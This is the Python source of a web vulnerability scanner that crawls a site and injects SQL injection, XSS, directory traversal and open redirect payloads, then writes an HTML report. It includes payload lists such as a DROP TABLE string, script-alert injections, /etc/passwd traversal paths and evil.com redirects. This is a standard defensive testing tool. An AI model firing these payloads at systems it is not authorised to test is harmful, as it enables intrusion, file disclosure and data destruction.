#!/usr/bin/env python3
"""
Web Vulnerability Scanner
==========================
Crawls a target website and tests for common vulnerabilities:
  - SQL Injection (SQLi)
  - Cross-Site Scripting (XSS)
  - Directory Traversal
  - Open Redirects

Outputs results to the terminal and generates an HTML report.

Author: Egwu Donatus Achema
Usage:
    python web_vuln_scanner.py --url http://testphp.vulnweb.com
    python web_vuln_scanner.py --url http://testphp.vulnweb.com --report report.html
    python web_vuln_scanner.py --url http://testphp.vulnweb.com --delay 1.0 --depth 3
"""

import argparse
import json
import re
import sys
import time
import urllib.parse
import urllib.request
import urllib.error
from collections import deque
from datetime import datetime
from html.parser import HTMLParser
from pathlib import Path
from typing import Optional

# ── ANSI Colours (terminal output) ────────────────────────────────────────────
class C:
    RED    = "\033[91m"
    YELLOW = "\033[93m"
    GREEN  = "\033[92m"
    CYAN   = "\033[96m"
    BOLD   = "\033[1m"
    RESET  = "\033[0m"

def banner():
    print(f"""{C.CYAN}{C.BOLD}
╔══════════════════════════════════════════════╗
║        Web Vulnerability Scanner v1.0        ║
║        Author: Egwu Donatus Achema           ║
╚══════════════════════════════════════════════╝
{C.RESET}""")

# ── Payloads ───────────────────────────────────────────────────────────────────
SQLI_PAYLOADS = [
    "'", "''", "' OR '1'='1", "' OR 1=1--", "\" OR 1=1--",
    "' OR 'x'='x", "1' ORDER BY 1--", "1 UNION SELECT NULL--",
    "'; DROP TABLE users--", "admin'--",
]

XSS_PAYLOADS = [
    "<script>alert('XSS')</script>",
    "<img src=x onerror=alert('XSS')>",
    "'\"><script>alert('XSS')</script>",
    "<svg onload=alert('XSS')>",
    "javascript:alert('XSS')",
    "<body onload=alert('XSS')>",
]

TRAVERSAL_PAYLOADS = [
    "../etc/passwd", "../../etc/passwd", "../../../etc/passwd",
    "..\\windows\\win.ini", "....//....//etc/passwd",
    "%2e%2e%2fetc%2fpasswd", "%252e%252e%252fetc%252fpasswd",
]

REDIRECT_PAYLOADS = [
    "https://evil.com", "//evil.com", "https://google.com",
    "//google.com", "/\\evil.com", "https%3A%2F%2Fevil.com",
]

# Signatures that indicate a vulnerability was triggered
SQLI_ERRORS = [
    "sql syntax", "mysql_fetch", "ora-", "pg_query", "sqlite_",
    "syntax error", "unclosed quotation", "you have an error in your sql",
    "warning: mysql", "division by zero", "supplied argument is not",
]

XSS_REFLECT = [
    "<script>alert('XSS')</script>",
    "onerror=alert('XSS')",
    "<svg onload=alert('XSS')>",
]

TRAVERSAL_SIGNATURES = [
    "root:x:0:0", "[boot loader]", "for 16-bit app support",
    "daemon:x:", "bin:x:", "/bin/bash",
]

REDIRECT_DOMAINS = ["evil.com", "google.com"]


# ══════════════════════════════════════════════════════════════════════════════
class Finding:
    """Represents a single vulnerability finding."""
    SEVERITY_ORDER = {"CRITICAL": 0, "HIGH": 1, "MEDIUM": 2, "LOW": 3, "INFO": 4}

    def __init__(self, vuln_type: str, severity: str, url: str,
                 parameter: str, payload: str, evidence: str):
        self.ts        = datetime.now().isoformat(timespec="seconds")
        self.vuln_type = vuln_type
        self.severity  = severity
        self.url       = url
        self.parameter = parameter
        self.payload   = payload
        self.evidence  = evidence[:200]

    def __str__(self):
        icons = {"CRITICAL": "💀", "HIGH": "🚨", "MEDIUM": "⚠", "LOW": "ℹ", "INFO": "•"}
        colours = {
            "CRITICAL": C.RED, "HIGH": C.RED,
            "MEDIUM": C.YELLOW, "LOW": C.CYAN, "INFO": C.GREEN,
        }
        icon   = icons.get(self.severity, "?")
        colour = colours.get(self.severity, C.RESET)
        return (f"{colour}{C.BOLD}{icon} [{self.severity}] {self.vuln_type}{C.RESET}\n"
                f"   URL       : {self.url}\n"
                f"   Parameter : {self.parameter}\n"
                f"   Payload   : {self.payload[:80]}\n"
                f"   Evidence  : {self.evidence[:100]}")

    def to_dict(self):
        return vars(self)


# ══════════════════════════════════════════════════════════════════════════════
class LinkExtractor(HTMLParser):
    """Extracts all href links from an HTML page."""

    def __init__(self, base_url: str):
        super().__init__()
        self.base_url = base_url
        self.links: list = []

    def handle_starttag(self, tag, attrs):
        attrs = dict(attrs)
        href = None
        if tag == "a":
            href = attrs.get("href")
        elif tag == "form":
            href = attrs.get("action", self.base_url)
        if href:
            full = urllib.parse.urljoin(self.base_url, href)
            if full.startswith(self.base_url):
                self.links.append(full)


# ══════════════════════════════════════════════════════════════════════════════
class FormExtractor(HTMLParser):
    """Extracts form actions and input field names from HTML."""

    def __init__(self, base_url: str):
        super().__init__()
        self.base_url  = base_url
        self.forms: list = []
        self._current: Optional[dict] = None

    def handle_starttag(self, tag, attrs):
        attrs = dict(attrs)
        if tag == "form":
            action = urllib.parse.urljoin(self.base_url, attrs.get("action", self.base_url))
            self._current = {
                "action": action,
                "method": attrs.get("method", "get").lower(),
                "inputs": [],
            }
        elif tag in ("input", "textarea", "select") and self._current is not None:
            name = attrs.get("name")
            if name:
                self._current["inputs"].append(name)

    def handle_endtag(self, tag):
        if tag == "form" and self._current:
            self.forms.append(self._current)
            self._current = None


# ══════════════════════════════════════════════════════════════════════════════
class Requester:
    """Handles all HTTP requests with rate limiting and error handling."""

    def __init__(self, delay: float = 0.5, timeout: int = 10,
                 user_agent: str = "WebVulnScanner/1.0"):
        self.delay      = delay
        self.timeout    = timeout
        self.headers    = {
            "User-Agent": user_agent,
            "Accept": "text/html,application/xhtml+xml,*/*",
        }
        self._last_req  = 0.0
        self.req_count  = 0

    def get(self, url: str, params: Optional[dict] = None) -> Optional[str]:
        if params:
            url = f"{url}?{urllib.parse.urlencode(params)}"
        return self._send(url)

    def post(self, url: str, data: dict) -> Optional[str]:
        encoded = urllib.parse.urlencode(data).encode()
        return self._send(url, data=encoded)

    def _send(self, url: str, data=None) -> Optional[str]:
        # Rate limiting
        elapsed = time.time() - self._last_req
        if elapsed < self.delay:
            time.sleep(self.delay - elapsed)

        try:
            req = urllib.request.Request(url, data=data, headers=self.headers)
            with urllib.request.urlopen(req, timeout=self.timeout) as resp:
                self._last_req = time.time()
                self.req_count += 1
                return resp.read().decode("utf-8", errors="replace")
        except urllib.error.HTTPError as e:
            return e.read().decode("utf-8", errors="replace")
        except Exception:
            return None


# ══════════════════════════════════════════════════════════════════════════════
class Crawler:
    """Crawls the target site and collects unique URLs up to a given depth."""

    def __init__(self, base_url: str, requester: Requester, max_depth: int = 2):
        self.base_url  = base_url.rstrip("/")
        self.requester = requester
        self.max_depth = max_depth
        self.visited:  set  = set()
        self.urls:     list = []

    def crawl(self) -> list:
        print(f"\n{C.CYAN}[*] Crawling {self.base_url} (depth={self.max_depth})...{C.RESET}")
        queue = deque([(self.base_url, 0)])

        while queue:
            url, depth = queue.popleft()
            if url in self.visited or depth > self.max_depth:
                continue
            self.visited.add(url)
            self.urls.append(url)

            html = self.requester.get(url)
            if not html:
                continue

            extractor = LinkExtractor(self.base_url)
            try:
                extractor.feed(html)
            except Exception:
                pass

            for link in extractor.links:
                clean = link.split("#")[0]
                if clean not in self.visited:
                    queue.append((clean, depth + 1))

        print(f"{C.GREEN}[+] Found {len(self.urls)} URLs to test.{C.RESET}")
        return self.urls


# ══════════════════════════════════════════════════════════════════════════════
class VulnScanner:
    """Core scanning engine — tests each URL for all vulnerability types."""

    def __init__(self, requester: Requester):
        self.req      = requester
        self.findings: list = []

    # ── Helpers ───────────────────────────────────────────────────────────────
    def _record(self, vuln_type, severity, url, param, payload, evidence):
        f = Finding(vuln_type, severity, url, param, payload, evidence)
        self.findings.append(f)
        print(f)
        print()

    def _get_params(self, url: str) -> dict:
        parsed = urllib.parse.urlparse(url)
        return dict(urllib.parse.parse_qsl(parsed.query))

    def _base_url(self, url: str) -> str:
        p = urllib.parse.urlparse(url)
        return f"{p.scheme}://{p.netloc}{p.path}"

    def _get_forms(self, url: str, html: str) -> list:
        extractor = FormExtractor(url)
        try:
            extractor.feed(html)
        except Exception:
            pass
        return extractor.forms

    # ── SQL Injection ─────────────────────────────────────────────────────────
    def test_sqli(self, url: str, html: str):
        params = self._get_params(url)
        base   = self._base_url(url)

        # Test URL parameters
        for param, original in params.items():
            for payload in SQLI_PAYLOADS:
                test_params = dict(params)
                test_params[param] = payload
                resp = self.req.get(base, test_params)
                if resp:
                    resp_lower = resp.lower()
                    for sig in SQLI_ERRORS:
                        if sig in resp_lower:
                            self._record(
                                "SQL Injection", "HIGH", url,
                                param, payload, sig
                            )
                            return  # One finding per URL is enough

        # Test forms
        for form in self._get_forms(url, html):
            for payload in SQLI_PAYLOADS[:3]:  # Limit form payloads
                data = {inp: payload for inp in form["inputs"]}
                if not data:
                    continue
                if form["method"] == "post":
                    resp = self.req.post(form["action"], data)
                else:
                    resp = self.req.get(form["action"], data)
                if resp:
                    resp_lower = resp.lower()
                    for sig in SQLI_ERRORS:
                        if sig in resp_lower:
                            self._record(
                                "SQL Injection", "HIGH", form["action"],
                                str(list(data.keys())), payload, sig
                            )
                            return

    # ── Cross-Site Scripting ──────────────────────────────────────────────────
    def test_xss(self, url: str, html: str):
        params = self._get_params(url)
        base   = self._base_url(url)

        for param, original in params.items():
            for payload in XSS_PAYLOADS:
                test_params = dict(params)
                test_params[param] = payload
                resp = self.req.get(base, test_params)
                if resp:
                    for sig in XSS_REFLECT:
                        if sig.lower() in resp.lower():
                            self._record(
                                "Cross-Site Scripting (XSS)", "HIGH", url,
                                param, payload, sig
                            )
                            return

        for form in self._get_forms(url, html):
            for payload in XSS_PAYLOADS[:3]:
                data = {inp: payload for inp in form["inputs"]}
                if not data:
                    continue
                if form["method"] == "post":
                    resp = self.req.post(form["action"], data)
                else:
                    resp = self.req.get(form["action"], data)
                if resp:
                    for sig in XSS_REFLECT:
                        if sig.lower() in resp.lower():
                            self._record(
                                "Cross-Site Scripting (XSS)", "HIGH", form["action"],
                                str(list(data.keys())), payload, sig
                            )
                            return

    # ── Directory Traversal ───────────────────────────────────────────────────
    def test_traversal(self, url: str):
        params = self._get_params(url)
        base   = self._base_url(url)

        for param in params:
            for payload in TRAVERSAL_PAYLOADS:
                test_params = dict(params)
                test_params[param] = payload
                resp = self.req.get(base, test_params)
                if resp:
                    for sig in TRAVERSAL_SIGNATURES:
                        if sig in resp:
                            self._record(
                                "Directory Traversal", "CRITICAL", url,
                                param, payload, sig
                            )
                            return

    # ── Open Redirect ─────────────────────────────────────────────────────────
    def test_open_redirect(self, url: str):
        params  = self._get_params(url)
        base    = self._base_url(url)
        targets = ["url", "redirect", "next", "return", "goto",
                   "dest", "destination", "redir", "target", "link"]

        for param in params:
            if param.lower() in targets:
                for payload in REDIRECT_PAYLOADS:
                    test_params = dict(params)
                    test_params[param] = payload
                    full_url = f"{base}?{urllib.parse.urlencode(test_params)}"
                    try:
                        req = urllib.request.Request(
                            full_url,
                            headers=self.req.headers
                        )
                        # Don't follow redirects — check Location header
                        opener = urllib.request.build_opener(
                            urllib.request.HTTPRedirectHandler()
                        )
                        with opener.open(req, timeout=self.req.timeout) as resp:
                            location = resp.headers.get("Location", "")
                            for domain in REDIRECT_DOMAINS:
                                if domain in location:
                                    self._record(
                                        "Open Redirect", "MEDIUM", url,
                                        param, payload,
                                        f"Redirects to: {location}"
                                    )
                                    return
                    except Exception:
                        pass

    # ── Main Scan Loop ────────────────────────────────────────────────────────
    def scan(self, urls: list):
        total = len(urls)
        print(f"\n{C.CYAN}[*] Starting vulnerability scan on {total} URL(s)...{C.RESET}\n")

        for i, url in enumerate(urls, 1):
            print(f"{C.BOLD}[{i}/{total}] Scanning: {url}{C.RESET}")
            html = self.req.get(url) or ""

            self.test_sqli(url, html)
            self.test_xss(url, html)
            self.test_traversal(url)
            self.test_open_redirect(url)

        print(f"\n{C.GREEN}{C.BOLD}[✔] Scan complete — "
              f"{len(self.findings)} finding(s) | "
              f"{self.req.req_count} requests sent.{C.RESET}\n")


# ══════════════════════════════════════════════════════════════════════════════
class ReportGenerator:
    """Generates a dark-themed HTML vulnerability report."""

    SEVERITY_COLOURS = {
        "CRITICAL": "#8e44ad",
        "HIGH":     "#e74c3c",
        "MEDIUM":   "#e67e22",
        "LOW":      "#2ecc71",
        "INFO":     "#3498db",
    }

    def generate(self, findings: list, target: str, path: str,
                 req_count: int, duration: float):
        rows = ""
        for f in findings:
            colour = self.SEVERITY_COLOURS.get(f.severity, "#fff")
            rows += (
                f"<tr>"
                f"<td>{f.ts}</td>"
                f"<td style='color:{colour};font-weight:bold'>{f.severity}</td>"
                f"<td>{f.vuln_type}</td>"
                f"<td style='word-break:break-all'>{f.url}</td>"
                f"<td>{f.parameter}</td>"
                f"<td style='font-family:monospace'>{f.payload[:80]}</td>"
                f"<td>{f.evidence}</td>"
                f"</tr>\n"
            )

        # Summary counts
        counts = {}
        for f in findings:
            counts[f.severity] = counts.get(f.severity, 0) + 1

        summary_html = ""
        for sev, colour in self.SEVERITY_COLOURS.items():
            count = counts.get(sev, 0)
            summary_html += (
                f"<div class='badge' style='border-color:{colour}'>"
                f"<span style='color:{colour}'>{sev}</span>"
                f"<strong>{count}</strong></div>"
            )

        html = f"""<!DOCTYPE html>
<html lang='en'>
<head>
  <meta charset='utf-8'>
  <title>Web Vulnerability Scan Report</title>
  <style>
    * {{ box-sizing: border-box; margin: 0; padding: 0; }}
    body {{ font-family: monospace; background: #0d1117; color: #c9d1d9; padding: 2rem; }}
    h1 {{ color: #58a6ff; margin-bottom: .5rem; }}
    .meta {{ color: #8b949e; font-size: .85em; margin-bottom: 1.5rem; }}
    .summary {{ display: flex; gap: 1rem; flex-wrap: wrap; margin-bottom: 2rem; }}
    .badge {{ border: 1px solid; border-radius: 8px; padding: .5rem 1rem;
              display: flex; flex-direction: column; align-items: center; min-width: 90px; }}
    .badge span {{ font-size: .75em; }}
    .badge strong {{ font-size: 1.5em; }}
    table {{ width: 100%; border-collapse: collapse; font-size: .82em; }}
    th {{ background: #161b22; color: #58a6ff; padding: .6rem .5rem; text-align: left; }}
    td {{ padding: .4rem .5rem; border-bottom: 1px solid #21262d; vertical-align: top; }}
    tr:hover {{ background: #161b22; }}
    .none {{ color: #2ecc71; font-size: 1.1em; margin-top: 1rem; }}
  </style>
</head>
<body>
  <h1>🛡 Web Vulnerability Scan Report</h1>
  <div class='meta'>
    Target: {target} &nbsp;|&nbsp;
    Scan Time: {datetime.now().strftime("%Y-%m-%d %H:%M")} &nbsp;|&nbsp;
    Duration: {duration:.1f}s &nbsp;|&nbsp;
    Requests: {req_count} &nbsp;|&nbsp;
    Findings: {len(findings)}
  </div>

  <div class='summary'>{summary_html}</div>

  {"<p class='none'>✔ No vulnerabilities found.</p>" if not findings else f"""
  <table>
    <thead>
      <tr>
        <th>Time</th><th>Severity</th><th>Type</th>
        <th>URL</th><th>Parameter</th><th>Payload</th><th>Evidence</th>
      </tr>
    </thead>
    <tbody>{rows}</tbody>
  </table>"""}
</body>
</html>"""

        Path(path).write_text(html, encoding="utf-8")
        print(f"{C.GREEN}[+] Report saved → {path}{C.RESET}")


# ══════════════════════════════════════════════════════════════════════════════
def parse_args():
    p = argparse.ArgumentParser(
        description="Web Vulnerability Scanner — SQLi, XSS, Traversal, Open Redirect"
    )
    p.add_argument("--url",    required=True, help="Target URL (e.g. http://testphp.vulnweb.com)")
    p.add_argument("--depth",  type=int, default=2, help="Crawl depth (default: 2)")
    p.add_argument("--delay",  type=float, default=0.5, help="Delay between requests in seconds (default: 0.5)")
    p.add_argument("--report", metavar="HTML", help="Save HTML report to this file")
    p.add_argument("--agent",  default="WebVulnScanner/1.0", help="Custom User-Agent string")
    return p.parse_args()


# ══════════════════════════════════════════════════════════════════════════════
if __name__ == "__main__":
    args = parse_args()
    banner()

    # Validate URL
    if not args.url.startswith(("http://", "https://")):
        print(f"{C.RED}[!] URL must start with http:// or https://{C.RESET}")
        sys.exit(1)

    start = time.time()

    requester = Requester(delay=args.delay, user_agent=args.agent)
    crawler   = Crawler(args.url, requester, max_depth=args.depth)
    scanner   = VulnScanner(requester)

    urls = crawler.crawl()
    scanner.scan(urls)

    duration = time.time() - start

    if args.report:
        ReportGenerator().generate(
            scanner.findings, args.url,
            args.report, requester.req_count, duration
        )
    else:
        print(f"{C.YELLOW}[!] Tip: Add --report report.html to save a full HTML report.{C.RESET}")
